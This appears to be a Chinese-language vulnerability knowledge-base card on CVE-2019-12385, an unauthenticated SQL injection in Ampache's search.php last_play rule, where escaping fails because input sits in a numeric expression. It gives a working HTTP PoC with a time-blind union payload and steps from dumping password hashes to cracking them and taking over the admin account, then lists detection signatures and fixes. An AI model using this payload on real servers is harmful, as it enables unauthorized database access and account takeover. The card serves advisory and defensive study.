---
id: web-generic-sqli-ampache-last-play-numeric-context-escape
title: Ampache <=3.9.1 search.php last_play 规则数值上下文 SQL 注入：Dba::escape 的 PDO::quote 去引号只能防字符串拼接，rule_1_input 直接拼进 UNIX_TIMESTAMP 表达式（CVE-2019-12385）
type: scenario
domain: web
path: web/generic/sqli
technique: ampache-last-play-numeric-context-sqli
tags:
- sqli
- php
- ampache
- cve
- pdo
- numeric-context
- time-blind
- union
cve:
- CVE-2019-12385
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: Ampache <= 3.9.1
verification:
  verified_by: V1276
  verified_at: '2026-12-14T22:34:27+08:00'
  notes: 已对照原文核对：Dba::escape 为 PDO::quote 后 substr 去首尾引号、search.class.php last_play 分支拼接 (UNIX_TIMESTAMP() - ($input * 86400))、PoC limit=0&operator=or&rule_1=last_play&rule_1_operator=1&rule_1_input=1))union+select+1+from+dual+where+sleep(5)--&action=search 及 CVE-2019-12385、Ampache<=3.9.1 均与原文一致；frontmatter 无 sources/source_url；未验证点：未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-ampache-last-play-numeric-context-escape/
draft: false
kb_aliases:
- CVE-2019-12385
- Ampache SQL注入
- Ampache search.php 注入
- last_play 注入
- Dba::escape PDO::quote
- rule_1_input 注入
---

## 一句话结论

Ampache <= 3.9.1 的搜索功能在 `last_play` 规则分支把用户输入用 `Dba::escape()`（内部 `PDO::quote` 后去掉首尾单引号）处理，再直接拼进 `(UNIX_TIMESTAMP() - ($input * 86400))` 这样的数值表达式；转义只对"引号内的字符串"有意义，而这里的上下文根本不需要引号，攻击者用 `1))union select 1 from dual where sleep(5)--` 一类纯数字/运算符 payload 即可注入。搜索页对任意访客开放，未授权即可做时间盲注/联合查询，进而 dump 数据库中的管理员会话与密码哈希（CVE-2019-12385）。

## 原理

- `Dba::escape` 的实现是 `$var = $dbh->quote($var); return substr($var, 1, -1);`：`PDO::quote` 给值加单引号并转义内部特殊字符，随后代码把外层引号去掉。这个函数的设计意图是让调用方自己再拼一对单引号，即只能覆盖"`'$input'`"这种字符串字面量上下文。
- `search.class.php` 的 `last_play` 分支写法是 `"(UNIX_TIMESTAMP() - ($input * 86400))"`：`$input` 位于算术表达式内部，没有引号包裹。数值上下文中不需要单引号即可注入——`1))` 先闭合括号，再接 `union select ...` 或 `and sleep(5)` 等，都不触碰被 `PDO::quote` 转义的单引号/反斜杠。
- 根因是把"转义函数"当成"注入防护"：转义只对特定上下文（字符串字面量）有效，一旦值被拼进标识符、数值表达式、LIMIT 等非字符串位置，转义不改变语法结构，注入依然成立。
- 危害面：搜索页未登录可访问，注入点对任意访客开放；可联合查询/时间盲注读取 `user` 表中的密码哈希与会话数据，配合该版本无盐 SHA-256 存储可进一步接管管理员账号。

## 触发条件

- 目标为 Ampache <= 3.9.1，`search.php` 可用（默认对访客开放搜索）。
- 请求中可控 `rule_1=last_play` 与 `rule_1_input`（搜索规则的输入值），且 `operator`/`limit`/`action=search` 参数按正常搜索流程提交。
- 数据库为 MySQL（payload 用到 `dual`、`sleep()`、`UNIX_TIMESTAMP()` 语义）。
- 无需登录态；带一个有效访客会话 Cookie 即可。

## 利用步骤

1. 访问搜索接口：`POST /search.php?type=song`，表单携带 `action=search`、`rule_1=last_play`、`rule_1_operator=1`、`rule_1_input=<payload>` 等参数。
2. 先验证时间盲注：`rule_1_input=1))union+select+1+from+dual+where+sleep(5)--`，页面稳定延迟约 5 秒即确认注入。
3. 进一步用联合查询读取数据（如 `user` 表的用户名/密码哈希/会话字段），或按布尔/时间盲注逐位取值。
4. 拿到管理员哈希后用离线字典/掩码爆破（该版本密码为无盐 SHA-256，见关联的弱随机密码生成问题），登录后台完成接管。

## PoC

```http
POST /search.php?type=song HTTP/1.1
Host: target
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Cookie: ampache=<session_id>

limit=0&operator=or&rule_1=last_play&rule_1_operator=1&rule_1_input=1))union+select+1+from+dual+where+sleep(5)--&action=search
```

响应耗时约 5 秒即确认注入成立；将 `sleep(5)` 换成联合查询字段即可取数。

## 变体与关联

- 同一转义函数在其它调用点若处于标识符/数值/排序字段位置，同样可注入——审计时应按"上下文"而不是按"是否调用 escape"判断安全性。
- 与之配套的账号接管链：该版本密码为无盐 SHA-256，重置密码又由 6 位双字符集弱随机生成，可用注入 dump 哈希后 hashcat 掩码秒破（见关联卡）。
- 与常规"字符串上下文转义不当"卡的区别：本注入点是数值表达式，payload 完全不需要引号，`PDO::quote` 的转义对它没有任何约束作用。

## 检测与防御

- 检测：搜索接口出现 `UNIX_TIMESTAMP` 表达式附近含 `))`、`union`、`sleep(`、`--` 等特征的请求；同一会话短时间内重复发送近似 payload 且响应耗时出现秒级跳变。
- 防御：所有查询参数化绑定（PDO prepare + bindValue），不要用"转义后拼接"；`last_play` 分支把 `rule_1_input` 强制转成整数（`(int)` 或 `filter_var`）再参与运算；升级到修复版本。
- 边界：本注入点不依赖引号，任何只针对引号的 WAF 规则/转义函数都无法拦截。
